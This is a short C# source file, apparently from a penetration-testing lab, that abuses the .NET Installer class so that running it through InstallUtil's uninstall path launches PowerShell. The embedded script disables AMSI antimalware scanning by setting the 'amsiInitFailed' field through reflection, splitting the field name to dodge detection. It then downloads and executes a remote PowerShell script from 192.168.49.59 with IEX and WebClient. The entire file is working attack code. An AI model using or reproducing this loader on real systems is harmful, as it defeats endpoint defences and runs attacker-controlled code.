using System;
using System.Management.Automation;
using System.Management.Automation.Runspaces;
using System.Configuration.Install;
using System.Net;
using System.ComponentModel;

[RunInstaller(true)]
public class Bypass : Installer
{
    public override void Uninstall(System.Collections.IDictionary savedState)
    {
        Runspace rs = RunspaceFactory.CreateRunspace();
        rs.Open();
        PowerShell ps = PowerShell.Create();
        ps.Runspace = rs;
        string cmd = @"
$a=[Ref].Assembly.GetTypes();
foreach($t in $a){if($t.Name -like '*siU*'){$f=$t.GetField('amsiIn'+'itFailed','NonPublic,Static');$f.SetValue($null,$true)}};
IEX(New-Object Net.WebClient).DownloadString('http://192.168.49.59:80/ps_runner_cradle.ps1')
";
        ps.AddScript(cmd);
        ps.Invoke();
        rs.Close();
    }
}
